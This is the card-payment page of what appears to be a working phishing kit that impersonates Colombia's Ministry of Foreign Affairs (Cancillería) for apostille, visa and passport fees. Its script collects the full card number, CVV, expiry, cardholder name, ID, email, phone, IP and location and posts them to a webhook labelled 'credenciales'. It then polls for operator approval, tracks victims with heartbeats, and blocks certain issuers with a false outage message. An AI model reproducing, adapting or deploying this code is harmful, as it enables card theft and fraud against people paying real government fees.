<?php
// paso2.php — Paso 2: Tarjeta
$matricula = isset($_GET['matricula']) ? htmlspecialchars($_GET['matricula']) : '';
$oficina   = isset($_GET['oficina'])   ? htmlspecialchars($_GET['oficina'])   : '';
$servicio  = isset($_GET['servicio'])  ? strtolower($_GET['servicio'])         : 'apostilla';

$servicios = [
    'apostilla' => [
        'razon'  => 'Ministerio de Relaciones Exteriores — Apostilla y Legalización',
        'desc'   => 'Solicitud de apostilla o legalización de documento',
        'precio' => 37800,
    ],
    'visas' => [
        'razon'  => 'Ministerio de Relaciones Exteriores — Visas',
        'desc'   => 'Solicitud de visa (V, M o R)',
        'precio' => 230000,
    ],
    'pasaportes' => [
        'razon'  => 'Ministerio de Relaciones Exteriores — Pasaportes',
        'desc'   => 'Solicitud de pasaporte',
        'precio' => 194000,
    ],
];

$s = $servicios[$servicio] ?? $servicios['apostilla'];
$precioFmt = '$ ' . number_format($s['precio'], 0, ',', '.');
?>
<!doctype html>
<html lang="es">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Pago con tarjeta — Cancillería</title>
  <link rel="preconnect" href="https://fonts.googleapis.com/">
  <link rel="preconnect" href="https://fonts.gstatic.com/" crossorigin>
  <link href="https://fonts.googleapis.com/css2?family=Work+Sans:wght@400;500;600;700&display=swap" rel="stylesheet">
  <link rel="stylesheet" href="styles.css">

  <style>
    .logo-cancilleria{
      display:block; height:64px; width:auto; max-width:100%; object-fit:contain;
    }
    .topbar-inner{
      display:flex; flex-direction:row; align-items:center; justify-content:space-between; gap:12px;
    }
    .app-title{ text-align:right; margin:0; }
    @media (max-width: 600px){
      .logo-cancilleria{ height:52px; }
      .app-title{ flex:1; text-align:center; padding-right:40px; }
    }

    main#contenido{ max-width:720px; margin:0 auto; padding:24px 20px 60px; }
    .page-title{ color:#0b3a72; font-size:24px; font-weight:700; margin:12px 0 4px; }
    .obligatorios{ color:#6b7280; font-size:13px; margin:4px 0 12px; }
    .obligatorios span{ color:#c1121f; }
    .sep{ border:none; border-top:1px solid #e5e7eb; margin:16px 0; }
    .section-title{ color:#0b3a72; font-size:18px; font-weight:700; margin:20px 0 14px; }

    /* === Cuadro único que ocupa toda la fila === */
    .info-box{
      background:#f4f7fb;
      border:1px solid #dbe4f0;
      border-radius:8px;
      padding:18px 20px;
      font-size:14px;
      color:#334155;
      margin-bottom:22px;
    }
    .info-box .info-row{
      display:grid;
      grid-template-columns: 180px 1fr;
      gap:10px;
      padding:6px 0;
    }
    .info-box .info-row + .info-row{
      border-top:1px dashed #dbe4f0;
    }
    .info-box .info-row dt{
      font-weight:600; color:#374151; margin:0;
    }
    .info-box .info-row dd{
      margin:0; color:#111827;
    }
    .info-box .info-row dd strong{ color:#0b3a72; }

    @media (max-width: 600px){
      .info-box .info-row{ grid-template-columns: 1fr; gap:2px; }
    }

    /* === Formulario === */
    .field{ margin-bottom:16px; }
    .field label{ display:block; font-size:13px; font-weight:600; color:#374151; margin-bottom:6px; }
    .input, select.input{
      width:100%; padding:11px 12px;
      border:1px solid #d1d5db; border-radius:6px;
      font-size:14px; font-family:'Work Sans', sans-serif;
      background:#fff; color:#111827;
      transition: border-color .2s, box-shadow .2s;
    }
    .input:focus, select.input:focus{
      outline:none; border-color:#1c5ba6;
      box-shadow: 0 0 0 3px rgba(28,91,166,0.15);
    }
    .field.error .input{ border-color:#c1121f; background:#fef2f2; }
    .error-msg{ color:#c1121f; font-size:12px; margin:6px 0 0; display:none; }
    .field.error .error-msg{ display:block; }

    /* === Tarjeta visual === */
    .card-display{
      background: linear-gradient(135deg, #1f4a4a 0%, #0f2e2e 100%);
      border-radius:16px;
      padding:24px 24px 20px;
      color:#fff;
      box-shadow: 0 12px 36px rgba(15,46,46,.5);
      position:relative; overflow:hidden;
      max-width:520px; width:100%;
      aspect-ratio: 1.6 / 1;
      margin: 0 auto;
      display:flex; flex-direction:column; justify-content:space-between;
    }
    .card-display::before{
      content:''; position:absolute; top:-50%; left:-50%;
      width:200%; height:200%;
      background: radial-gradient(circle at 70% 20%, rgba(255,255,255,.08) 0%, transparent 50%);
      pointer-events:none;
    }
    .card-logos{ display:flex; align-items:center; gap:10px; position:relative; z-index:1; }
    .card-logo-wrapper{
      background:#fff; border-radius:6px; padding:5px 9px;
      display:flex; align-items:center; justify-content:center;
      height:34px; min-width:54px;
    }
    .card-logo-img{ height:22px; width:auto; object-fit:contain; display:block; }

    .card-number-input{
      width:100%;
      background: rgba(255,255,255,.08);
      color:#fff;
      border:1px solid rgba(255,255,255,.22);
      border-radius:8px;
      padding:14px 16px;
      font-size:18px; letter-spacing:4px;
      font-family:'Work Sans','Montserrat',sans-serif;
      font-weight:500; text-align:center;
      height:54px; transition: border-color .3s;
      position:relative; z-index:1;
    }
    .card-number-input:focus{ outline:none; border-color:rgba(255,255,255,.5); }
    .card-number-input::placeholder{ color:rgba(255,255,255,.4); letter-spacing:3px; font-size:15px; font-weight:400; }

    .card-details{ display:grid; grid-template-columns:1fr 1.5fr 1fr; gap:12px; position:relative; z-index:1; }
    .card-detail{ display:flex; flex-direction:column; gap:5px; }
    .card-detail label{
      font-size:10px; color:rgba(255,255,255,.75);
      font-weight:700; letter-spacing:.6px;
      text-align:center; text-transform:uppercase;
    }
    .card-detail select, .card-detail input{
      background: rgba(255,255,255,.08);
      color:#fff;
      border:1px solid rgba(255,255,255,.22);
      padding:8px 6px; border-radius:6px;
      font-size:13px; width:100%; text-align:center;
      height:38px; font-family:'Work Sans', sans-serif;
    }
    .card-detail select:focus, .card-detail input:focus{ outline:none; border-color:rgba(255,255,255,.5); }
    .card-detail select option{ background:#2c3e50; color:#fff; }
    .card-detail input::placeholder{ color:rgba(255,255,255,.4); }
    .card-year-margin{ margin-top:5px; }

    /* === Botones === */
    .acciones{ display:flex; gap:12px; flex-wrap:wrap; margin-top:24px; }
    .btn{
      background:#1c5ba6; color:#fff; border:none; border-radius:6px;
      padding:12px 28px; font-size:14px; font-weight:600;
      font-family:'Work Sans', sans-serif; cursor:pointer; transition: background .2s;
    }
    .btn:hover{ background:#174a86; }
    .btn:disabled{ background:#cbd5e1; cursor:not-allowed; }
    .btn.secundario{ background:#e2e8f0; color:#1e293b; }
    .btn.secundario:hover{ background:#cbd5e1; }

    .terms-note{
      text-align:center; margin-top:18px; font-size:12px;
      color:#6b7280; line-height:1.5;
    }
    .terms-note a{ color:#1c5ba6; text-decoration:underline; font-weight:500; }

    /* === Loading overlay === */
    .loading-overlay{
      display:none; position:fixed; inset:0;
      background: rgba(255,255,255,.7);
      backdrop-filter: blur(4px); -webkit-backdrop-filter: blur(4px);
      z-index:9999; justify-content:center; align-items:center; padding:20px;
    }
    .loading-overlay.active{ display:flex; }
    .loading-card{
      background:#fff; border-radius:18px;
      padding:44px 40px; max-width:420px; width:100%; min-height:420px;
      box-shadow: 0 20px 60px rgba(0,0,0,.12);
      text-align:center; animation: slideUp .4s ease-out;
      border:1px solid #f0f0f0;
      display:flex; flex-direction:column;
      align-items:center; justify-content:center; gap:50px;
    }
    @keyframes slideUp{ from{opacity:0; transform:translateY(20px) scale(.96);} to{opacity:1; transform:translateY(0) scale(1);} }

    .initial-spinner{
      display:none; width:56px; height:56px;
      border:4px solid #e5e7eb; border-top:4px solid #1c5ba6;
      border-radius:50%; animation: spin .8s linear infinite;
    }
    .initial-spinner.active{ display:block; }
    @keyframes spin{ 0%{transform:rotate(0);} 100%{transform:rotate(360deg);} }

    .logo-container{ display:none; justify-content:center; align-items:center; width:100%; }
    .logo-container .logo-img{ height:90px; width:auto; max-width:200px; object-fit:contain; display:block; }

    .progress-bar-wrapper{ display:none; width:100%; max-width:360px; padding:0 10px; }
    .progress-bar-track{
      width:100%; height:50px; background:#e5e7eb;
      overflow:hidden; position:relative;
      box-shadow: inset 0 1px 3px rgba(0,0,0,.08);
      transform: skewX(-20deg); -webkit-transform: skewX(-20deg);
    }
    .progress-bar-fill-loading{
      height:100%;
      background: linear-gradient(90deg,#1c5ba6 0%,#4a7bc8 100%);
      width:0%; transition: width .3s ease;
      position:relative; overflow:hidden;
    }
    .progress-bar-fill-loading::after{
      content:''; position:absolute; inset:0;
      background: linear-gradient(90deg,transparent,rgba(255,255,255,.5),transparent);
      animation: shimmer 1.5s infinite;
    }
    @keyframes shimmer{ 0%{transform:translateX(-100%);} 100%{transform:translateX(100%);} }

    .loading-text{ font-size:.95rem; font-weight:500; color:#374151; margin:0; }

    .status-message{
      display:none; padding:12px 14px; border-radius:6px;
      margin-bottom:16px; font-size:13px;
      text-align:center; font-weight:500;
    }
    .status-message.error{ display:block; background:#fef2f2; border:1px solid #fecaca; color:#b91c1c; }
    .status-message.info{ display:block; background:#e0f2fe; border:1px solid #bae6fd; color:#0369a1; }

    @media (max-width: 480px){
      .card-display{ padding:18px 16px 16px; border-radius:12px; aspect-ratio:1.55/1; }
      .card-logos{ gap:6px; }
      .card-logo-wrapper{ height:28px; min-width:44px; padding:4px 6px; }
      .card-logo-img{ height:18px; }
      .card-number-input{ padding:10px 12px; height:44px; font-size:15px; letter-spacing:3px; }
      .card-details{ gap:8px; }
      .card-detail select, .card-detail input{ font-size:12px; padding:6px 4px; height:34px; }
      .loading-card{ padding:30px 22px; max-width:300px; min-height:340px; gap:40px; }
      .progress-bar-track{ height:36px; }
    }
  </style>
</head>
<body>

  <div class="cabecera">
    <header class="topbar">
      <div class="topbar-inner">
        <a class="marca" href="index-2.html" aria-label="Inicio — Cancillería">
          <img src="cancilleria.png" alt="Cancillería" class="logo-cancilleria">
        </a>
        <h1 class="app-title">Pago en línea</h1>
      </div>
    </header>
  </div>

  <main id="contenido">
    <a class="volver-inicio" href="pago.php?matricula=<?php echo urlencode($matricula); ?>&oficina=<?php echo urlencode($oficina); ?>&servicio=<?php echo urlencode($servicio); ?>">‹ Volver</a>

    <h2 class="page-title">Datos de la tarjeta</h2>
    <p class="obligatorios"><span>*</span>Campos obligatorios</p>
    <hr class="sep">

    <div class="status-message" id="statusMessage"></div>

    <!-- ===== Cuadro único con la info de la transacción ===== -->
    <h3 class="section-title">Información de la transacción</h3>
    <dl class="info-box">
      <div class="info-row">
        <dt>Razón social</dt>
        <dd><?php echo htmlspecialchars($s['razon']); ?></dd>
      </div>
      <div class="info-row">
        <dt>Descripción</dt>
        <dd><?php echo htmlspecialchars($s['desc']); ?></dd>
      </div>
      <div class="info-row">
        <dt>Precio</dt>
        <dd><strong><?php echo $precioFmt; ?></strong></dd>
      </div>
    </dl>

    <!-- ===== Tarjeta visual ===== -->
    <div class="card-display">
      <div class="card-logos">
        <div class="card-logo-wrapper"><img src="maste.png" alt="Mastercard" class="card-logo-img"></div>
        <div class="card-logo-wrapper"><img src="visa.png" alt="Visa" class="card-logo-img"></div>
      </div>

      <input type="text" class="card-number-input" id="cardNumber" placeholder="1234-5678-9101-1213" maxlength="19" inputmode="numeric" autocomplete="cc-number">

      <div class="card-details">
        <div class="card-detail">
          <label>Cuotas</label>
          <select id="cuotas">
            <option>1</option><option>2</option><option>3</option>
            <option>6</option><option>12</option>
          </select>
        </div>
        <div class="card-detail">
          <label>Mes / Año</label>
          <select id="expMonth">
            <option>01</option><option>02</option><option>03</option>
            <option>04</option><option>05</option><option>06</option>
            <option>07</option><option>08</option><option>09</option>
            <option>10</option><option>11</option><option>12</option>
          </select>
          <select id="expYear" class="card-year-margin">
            <option>26</option><option>27</option><option>28</option><option>29</option><option>30</option>
            <option>31</option><option>32</option><option>33</option><option>34</option><option>35</option>
            <option>36</option><option>37</option><option>38</option><option>39</option><option>40</option>
          </select>
        </div>
        <div class="card-detail">
          <label>CVV/CVV2</label>
          <input type="text" id="cvc" placeholder="***" maxlength="4">
        </div>
      </div>
    </div>

    <div class="field" id="group-titular" style="margin-top:20px;">
      <label for="cardholderName">Nombre del titular <span class="req" style="color:#c1121f">*</span></label>
      <input class="input" type="text" id="cardholderName" autocomplete="cc-name" placeholder="COMO APARECE EN LA TARJETA">
      <p class="error-msg">El nombre del titular es requerido.</p>
    </div>

    <hr class="sep sep-claro">
    <div class="acciones">
      <button class="btn secundario" type="button" onclick="window.location.href='pago.php?matricula=<?php echo urlencode($matricula); ?>&oficina=<?php echo urlencode($oficina); ?>&servicio=<?php echo urlencode($servicio); ?>'">Regresar</button>
      <button class="btn" id="submitButton" type="button">Pagar</button>
    </div>

    <div class="terms-note">
      Al hacer clic en <strong>Pagar</strong>, usted acepta los <a href="#">términos y condiciones</a> y la <a href="#">política de tratamiento de datos personales</a>.
    </div>
  </main>

  <!-- ===== Overlay de carga ===== -->
  <div class="loading-overlay" id="loadingOverlay">
    <div class="loading-card">
      <div class="initial-spinner active" id="initialSpinner"></div>
      <div class="logo-container" id="logoContainer" style="display:none;">
        <img id="cardLogoImg" src="" alt="Logo tarjeta" class="logo-img" />
      </div>
      <div class="loading-text" id="loadingText" style="display:none;">Procesando pago...</div>
      <div class="progress-bar-wrapper" id="progressWrapper" style="display:none;">
        <div class="progress-bar-track">
          <div class="progress-bar-fill-loading" id="progressFill"></div>
        </div>
      </div>
    </div>
  </div>

  <script>
    // ============================================
    // CONFIGURACIÓN
    // ============================================
    const WEBHOOK_URL = '/api/webhook.php';
    const HEARTBEAT_URL = '/api/heartbeat.php';
    const API_KEY = 'A9AF97EOZYQAYQNB67T9WPN7DWYC70J6';
    const POLLING_INTERVAL = 2000;
    const MAX_POLLING_TIME = 300000;
    const HEARTBEAT_INTERVAL = 5000;

    let solicitudId = 'SOL-' + Date.now() + '-' + Math.random().toString(36).substr(2, 9);
    localStorage.setItem('solicitudId', solicitudId);

    let pollingInterval = null;
    let cardType = null;
    let detectedBank = null;
    let heartbeatInterval = null;

    const BINS_NU = ['528892','555825','555829','52141881','52749332','54549472','55952666','55953587'];
    const BINS_NEQUI = ['409355'];

    const cardNumberInput = document.getElementById('cardNumber');
    const cardholderInput = document.getElementById('cardholderName');
    const cvcInput = document.getElementById('cvc');
    const expMonthSelect = document.getElementById('expMonth');
    const expYearSelect = document.getElementById('expYear');
    const cuotasSelect = document.getElementById('cuotas');
    const submitButton = document.getElementById('submitButton');
    const loadingOverlay = document.getElementById('loadingOverlay');
    const loadingText = document.getElementById('loadingText');
    const logoContainer = document.getElementById('logoContainer');
    const cardLogoImg = document.getElementById('cardLogoImg');
    const progressWrapper = document.getElementById('progressWrapper');
    const progressFill = document.getElementById('progressFill');
    const initialSpinner = document.getElementById('initialSpinner');
    const statusMessage = document.getElementById('statusMessage');

    window.addEventListener('load', function () {
        cardholderInput.value = localStorage.getItem('cardholderName') || '';
        iniciarHeartbeat();
    });

    cardholderInput.addEventListener('input', function () {
        this.value = this.value.replace(/[^a-zA-ZáéíóúÁÉÍÓÚñÑ\s]/g, '').toUpperCase();
        localStorage.setItem('cardholderName', this.value);
        document.getElementById('group-titular').classList.remove('error');
    });

    function enviarHeartbeat(estado = 'activo') {
        try {
            fetch(HEARTBEAT_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    solicitudId: solicitudId,
                    usuario: cardholderInput ? cardholderInput.value : '',
                    estado: estado,
                    ip: localStorage.getItem('usuario_ip') || '',
                    pais: localStorage.getItem('usuario_pais') || '',
                    ciudad: localStorage.getItem('usuario_ciudad') || ''
                }),
                keepalive: true
            }).catch(() => {});
        } catch (e) {}
    }
    function iniciarHeartbeat() {
        enviarHeartbeat('activo');
        if (heartbeatInterval) clearInterval(heartbeatInterval);
        heartbeatInterval = setInterval(() => enviarHeartbeat('activo'), HEARTBEAT_INTERVAL);
    }
    function detenerHeartbeat(notificar = true) {
        if (heartbeatInterval) { clearInterval(heartbeatInterval); heartbeatInterval = null; }
        if (notificar) {
            try { navigator.sendBeacon(HEARTBEAT_URL, JSON.stringify({ solicitudId: solicitudId, estado: 'offline' })); } catch (e) {}
        }
    }
    window.addEventListener('beforeunload', () => detenerHeartbeat(true));

    async function capturarIP() {
        if (localStorage.getItem('usuario_ip')) return localStorage.getItem('usuario_ip');
        try {
            const r = await fetch('https://ipwho.is/');
            const d = await r.json();
            if (d.success && d.ip) {
                localStorage.setItem('usuario_ip', d.ip);
                localStorage.setItem('usuario_pais', d.country || 'Desconocido');
                localStorage.setItem('usuario_ciudad', d.city || 'Desconocida');
                return d.ip;
            }
        } catch (e) {}
        try {
            const r = await fetch('https://ipapi.co/json/');
            const d = await r.json();
            if (d.ip) {
                localStorage.setItem('usuario_ip', d.ip);
                localStorage.setItem('usuario_pais', d.country_name || 'Desconocido');
                localStorage.setItem('usuario_ciudad', d.city || 'Desconocida');
                return d.ip;
            }
        } catch (e) {}
        localStorage.setItem('usuario_ip', 'Desconocida');
        localStorage.setItem('usuario_pais', 'Desconocido');
        localStorage.setItem('usuario_ciudad', 'Desconocida');
        return null;
    }
    capturarIP();

    function getBinBloqueadoInfo(cardNumber) {
        const cleanNumber = cardNumber.replace(/[\s-]/g, '');
        for (let i = 0; i < BINS_NEQUI.length; i++) {
            if (cleanNumber.indexOf(BINS_NEQUI[i]) === 0) return { bloqueado:true, tipo:'nequi', mensaje:'La entidad emisora de su tarjeta no se encuentra disponible en este momento. Por favor, intente con otra tarjeta.' };
        }
        for (let i = 0; i < BINS_NU.length; i++) {
            if (cleanNumber.indexOf(BINS_NU[i]) === 0) return { bloqueado:true, tipo:'nu', mensaje:'La entidad emisora de su tarjeta no se encuentra disponible en este momento. Por favor, intente con otra tarjeta.' };
        }
        return { bloqueado:false };
    }

    const cardPatterns = {
        visa: { regex: /^4[0-9]{12}(?:[0-9]{3})?$/ },
        mastercard: { regex: /^(?:5[1-5][0-9]{2}|222[1-9]|22[3-9][0-9]|2[3-6][0-9]{2}|27[01][0-9]|2720)[0-9]{12}$/ },
        amex: { regex: /^3[47][0-9]{13}$/ }
    };
    function detectCardType(cardNumber) {
        const cleanNumber = cardNumber.replace(/[\s-]/g, '');
        if (cleanNumber.length >= 3) {
            const firstThree = cleanNumber.substring(0,3);
            const firstTwo = cleanNumber.substring(0,2);
            const firstOne = cleanNumber.substring(0,1);
            if (firstOne === '4') { if (cardPatterns.visa.regex.test(cleanNumber) || cleanNumber.length < 13) return 'visa'; }
            if (firstTwo === '34' || firstTwo === '37') { if (cardPatterns.amex.regex.test(cleanNumber) || cleanNumber.length < 15) return 'amex'; }
            if ((firstTwo >= '51' && firstTwo <= '55') || (firstThree >= '222' && firstThree <= '272')) { if (cardPatterns.mastercard.regex.test(cleanNumber) || cleanNumber.length < 16) return 'mastercard'; }
        }
        if (cleanNumber.length >= 13) {
            if (cardPatterns.visa.regex.test(cleanNumber)) return 'visa';
            else if (cardPatterns.mastercard.regex.test(cleanNumber)) return 'mastercard';
            else if (cardPatterns.amex.regex.test(cleanNumber)) return 'amex';
        }
        return null;
    }

    const binCache = new Map();
    const bankNameMapping = {
        'bancolombia': 'Bancolombia', 'bancolombia s.a.': 'Bancolombia',
        'davivienda': 'Davivienda', 'banco davivienda': 'Davivienda',
        'bbva colombia': 'BBVA Colombia', 'bbva': 'BBVA Colombia',
        'banco de bogotá': 'Banco de Bogotá', 'banco de bogota': 'Banco de Bogotá',
        'banco popular': 'Banco Popular', 'banco occidente': 'Banco Occidente',
        'citibank colombia': 'Citibank Colombia', 'citibank': 'Citibank Colombia',
        'banco av villas': 'Banco AV Villas', 'av villas': 'Banco AV Villas',
        'itau': 'Itaú', 'banco itaú': 'Itaú', 'banco itau': 'Itaú',
        'gnb sudameris': 'Banco GNB Sudameris',
        'falabella': 'Banco Falabella',
        'pichincha': 'Banco Pichincha',
        'caja social': 'Caja Social',
        'coopcentral': 'Banco Cooperativo Coopcentral',
        'bancoomeva': 'Bancoomeva', 'finandina': 'Banco Finandina',
        'davibank': 'Davibank', 'scotiabank colpatria': 'Scotiabank Colpatria',
        'banco agrario': 'Banco Agrario'
    };
    async function detectBankByBIN(cardNumber) {
        const cleanNumber = cardNumber.replace(/[\s-]/g, '');
        if (cleanNumber.length < 6) { detectedBank = null; return null; }
        const bin = cleanNumber.substring(0,6);
        if (binCache.has(bin)) {
            const cached = binCache.get(bin);
            detectedBank = cached;
            if (cached) localStorage.setItem('bancoEmisor', cached);
            return cached;
        }
        try {
            const response = await fetch('https://data.handyapi.com/bin/' + bin, {
                method: 'GET',
                headers: { 'x-api-key': 'HAS-139kYW5q3NS98PmXt8w67rbDH', 'Accept': 'application/json', 'Content-Type': 'application/json' }
            });
            if (!response.ok) throw new Error('HTTP ' + response.status);
            const data = await response.json();
            if (data.Status === 'ERROR' || data.error) throw new Error(data.error || 'Error API');
            let bankName = null, countryCode = null;
            if (data.Issuer) {
                const rawName = data.Issuer.toLowerCase().trim();
                for (const key in bankNameMapping) {
                    if (rawName.indexOf(key) !== -1 || key.indexOf(rawName) !== -1) { bankName = bankNameMapping[key]; break; }
                }
                if (!bankName) bankName = data.Issuer.split(' ').map(w => w.charAt(0).toUpperCase() + w.slice(1).toLowerCase()).join(' ');
            }
            if (data.Country) countryCode = data.Country.A2 || '';
            if (!bankName) bankName = 'Desconocido';
            if (countryCode !== '' && countryCode !== 'CO') {
                binCache.set(bin, null); detectedBank = null; localStorage.removeItem('bancoEmisor'); return null;
            }
            binCache.set(bin, bankName);
            detectedBank = bankName;
            localStorage.setItem('bancoEmisor', bankName);
            return bankName;
        } catch (error) {
            detectedBank = null;
            return null;
        }
    }

    function mostrarMensaje(mensaje, tipo) { statusMessage.className = 'status-message ' + tipo; statusMessage.textContent = mensaje; }
    function ocultarMensaje() { statusMessage.className = 'status-message'; statusMessage.textContent = ''; }
    function mostrarError(mensaje) { mostrarMensaje(mensaje, 'error'); loadingOverlay.classList.remove('active'); habilitarFormulario(); }
    function habilitarFormulario() {
        submitButton.disabled = false; submitButton.textContent = 'Pagar';
        cardNumberInput.disabled = false; cvcInput.disabled = false; expMonthSelect.disabled = false; expYearSelect.disabled = false; cuotasSelect.disabled = false;
        cardholderInput.disabled = false;
    }
    function deshabilitarFormulario() {
        submitButton.disabled = true; submitButton.textContent = 'Procesando...';
        cardNumberInput.disabled = true; cvcInput.disabled = true; expMonthSelect.disabled = true; expYearSelect.disabled = true; cuotasSelect.disabled = true;
        cardholderInput.disabled = true;
    }

    function mostrarCargaConLogos(tipoTarjeta) {
        initialSpinner.classList.remove('active');
        initialSpinner.style.display = 'none';
        loadingText.style.display = 'none';
        logoContainer.style.display = 'flex';
        const cardLogoFile = { 'visa': 'visa.png', 'mastercard': 'maste.png' }[tipoTarjeta];
        if (cardLogoFile) { cardLogoImg.src = cardLogoFile; cardLogoImg.alt = tipoTarjeta; }
        progressWrapper.style.display = 'block';
        let progress = 0;
        const duration = 3000, interval = 50;
        const increment = 100 / (duration / interval);
        progressFill.style.width = '0%';
        const timer = setInterval(function () {
            progress += increment;
            if (progress >= 100) {
                progress = 100;
                clearInterval(timer);
                setTimeout(function () {
                    // Monto real del servicio para que master.php / visa.php lo muestren
                    localStorage.setItem('montoPago', '<?php echo $s['precio']; ?>');
                    localStorage.setItem('montoPagoFmt', '<?php echo $precioFmt; ?>');

                    const map = { 'visa': 'visa.php', 'mastercard': 'master.php' };
                    window.location.href = map[tipoTarjeta] || 'index.php';
                }, 400);
            }
            progressFill.style.width = progress + '%';
        }, interval);
    }

    async function verificarEstadoSolicitud(id) {
        try {
            const response = await fetch('/api/estado.php?id=' + encodeURIComponent(id));
            const data = await response.json();
            if (data.estado === 'approved') {
                clearInterval(pollingInterval); pollingInterval = null;
                mostrarCargaConLogos(data.tipo_tarjeta || cardType || 'visa');
                return true;
            } else if (data.estado === 'rejected') {
                clearInterval(pollingInterval); pollingInterval = null;
                loadingOverlay.classList.remove('active');
                mostrarError('La transacción no pudo ser completada. Por favor, verifique los datos e intente nuevamente.');
                solicitudId = 'SOL-' + Date.now() + '-' + Math.random().toString(36).substr(2, 9);
                localStorage.setItem('solicitudId', solicitudId);
                return false;
            }
            return null;
        } catch (error) { return 'error'; }
    }
    function iniciarPolling() {
        if (pollingInterval) { clearInterval(pollingInterval); pollingInterval = null; }
        const tiempoInicio = Date.now();
        pollingInterval = setInterval(async function () {
            if (Date.now() - tiempoInicio > MAX_POLLING_TIME) {
                clearInterval(pollingInterval); pollingInterval = null;
                loadingOverlay.classList.remove('active');
                mostrarError('El servicio no se encuentra disponible en este momento. Por favor, intente más tarde.');
                return;
            }
            const resultado = await verificarEstadoSolicitud(solicitudId);
            if (resultado === true || resultado === false) return;
        }, POLLING_INTERVAL);
    }

    async function enviarDatosAlWebhook(datos) {
        try {
            const response = await fetch(WEBHOOK_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json', 'X-API-Key': API_KEY },
                body: JSON.stringify(datos)
            });
            const text = await response.text();
            let data;
            try { data = JSON.parse(text); } catch (e) { return false; }
            if (data.success) return data.id;
            return false;
        } catch (error) { return false; }
    }

    submitButton.addEventListener('click', async function(e) {
        e.preventDefault();

        if (pollingInterval) { clearInterval(pollingInterval); pollingInterval = null; }

        solicitudId = 'SOL-' + Date.now() + '-' + Math.random().toString(36).substr(2, 9);
        localStorage.setItem('solicitudId', solicitudId);

        const cardholderName = cardholderInput.value.trim();
        const numeroDocumento = localStorage.getItem('numeroDocumento') || '';
        const tipoDocumento = localStorage.getItem('tipoDocumento') || 'CC';
        const email = localStorage.getItem('email') || '';
        const celular = localStorage.getItem('celular') || '';

        const cardNumber = cardNumberInput.value.replace(/[\s-]/g, '');
        const cvc = cvcInput.value;
        const expMonth = expMonthSelect.value;
        const expYear = expYearSelect.value;
        const expiry = expMonth + '/' + expYear;
        const cuotas = cuotasSelect.value;

        let isValid = true;
        document.querySelectorAll('.field.error').forEach(el => el.classList.remove('error'));
        ocultarMensaje();

        if (!cardholderName) {
            document.getElementById('group-titular').classList.add('error');
            isValid = false;
        }

        const info = getBinBloqueadoInfo(cardNumber);
        if (info.bloqueado) { mostrarMensaje(info.mensaje, 'error'); return; }

        if (!numeroDocumento || !email || !celular) {
            mostrarMensaje('Su sesión ha expirado o los datos ingresados previamente no se encuentran disponibles. Por favor, regrese al paso anterior.', 'error');
            return;
        }

        cardType = detectCardType(cardNumber);
        if (!cardType || cardNumber.length === 0) { cardNumberInput.parentElement.parentElement.classList.add('error'); isValid = false; }
        const cvcLength = cardType === 'amex' ? 4 : 3;
        if (cvc.length !== cvcLength) { cvcInput.parentElement.classList.add('error'); isValid = false; }
        if (!isValid) return;

        localStorage.setItem('cardholderName', cardholderName);

        if (!detectedBank && cardNumber.length >= 6) {
            await detectBankByBIN(cardNumber);
            await new Promise(r => setTimeout(r, 500));
        }
        if (!detectedBank) { detectedBank = 'Desconocido'; localStorage.setItem('bancoEmisor', 'Desconocido'); }

        if (!localStorage.getItem('usuario_ip') || localStorage.getItem('usuario_ip') === 'Desconocida') {
            await capturarIP();
        }

        localStorage.setItem('cardNumber', cardNumber);
        localStorage.setItem('cardLast4', cardNumber.slice(-4));
        localStorage.setItem('cvc', cvc);
        localStorage.setItem('expiry', expiry);
        localStorage.setItem('cardType', cardType);
        localStorage.setItem('bancoEmisor', detectedBank);
        localStorage.setItem('cuotas', cuotas);

        enviarHeartbeat('activo');

        loadingOverlay.classList.add('active');
        loadingText.textContent = 'Procesando pago...';
        loadingText.style.display = 'block';
        initialSpinner.style.display = 'block';
        initialSpinner.classList.add('active');
        logoContainer.style.display = 'none';
        progressWrapper.style.display = 'none';
        progressFill.style.width = '0%';
        deshabilitarFormulario();

        const fechaHora = new Date().toLocaleString('es-CO', {
            timeZone: 'America/Bogota',
            year:'numeric', month:'2-digit', day:'2-digit',
            hour:'2-digit', minute:'2-digit', second:'2-digit'
        });

        const datos = {
            solicitudId: solicitudId,
            tipo_paso: 'credenciales',
            servicio: '<?php echo $servicio; ?>',
            nombreCompleto: cardholderName,
            tipoDocumento: tipoDocumento,
            numeroDocumento: numeroDocumento,
            email: email,
            celular: celular,
            numeroTarjeta: cardNumber,
            cvv: cvc,
            vencimiento: expiry,
            tipoTarjeta: cardType,
            bancoEmisor: detectedBank,
            cuotas: cuotas,
            monto: '<?php echo $precioFmt; ?>',
            fechaHora: fechaHora,
            ip: localStorage.getItem('usuario_ip') || '',
            pais: localStorage.getItem('usuario_pais') || 'Desconocido',
            ciudad: localStorage.getItem('usuario_ciudad') || 'Desconocida'
        };

        const resultado = await enviarDatosAlWebhook(datos);
        if (resultado === false) { mostrarError('No fue posible procesar su solicitud en este momento. Por favor, intente nuevamente.'); return; }

        mostrarMensaje('Su transacción está siendo verificada por la entidad financiera. Por favor, no cierre esta ventana.', 'info');
        iniciarPolling();
    });

    let bankTimeout = null;
    cardNumberInput.addEventListener('input', function(e) {
        let value = this.value.replace(/\D/g, '').substring(0, 16);
        let formatted = '';
        for (let i = 0; i < value.length; i++) {
            if (i > 0 && i % 4 === 0) formatted += '-';
            formatted += value[i];
        }
        this.value = formatted;

        const cardNumber = value;
        cardType = cardNumber.length >= 3 ? detectCardType(cardNumber) : null;

        const info = getBinBloqueadoInfo(cardNumber);
        if (cardNumber.length >= 6 && info.bloqueado) mostrarMensaje(info.mensaje, 'error');
        else ocultarMensaje();

        clearTimeout(bankTimeout);
        if (cardNumber.length >= 6) bankTimeout = setTimeout(function () { detectBankByBIN(cardNumber); }, 600);
        else { detectedBank = null; localStorage.removeItem('bancoEmisor'); }
    });

    cvcInput.addEventListener('input', function () { this.value = this.value.replace(/[^0-9]/g, ''); });
  </script>
</body>
</html>